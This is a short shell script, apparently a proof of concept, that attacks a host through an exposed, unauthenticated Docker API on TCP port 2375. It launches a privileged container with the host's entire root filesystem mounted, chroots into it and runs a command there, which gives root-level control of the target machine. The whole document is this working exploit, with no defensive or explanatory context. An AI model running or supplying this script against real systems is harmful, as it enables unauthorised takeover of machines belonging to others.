#!/bin/sh
host="$1"
docker -H "tcp://$host:2375" run -d --privileged -v /:/mnt alpine chroot /mnt sh -c "id"
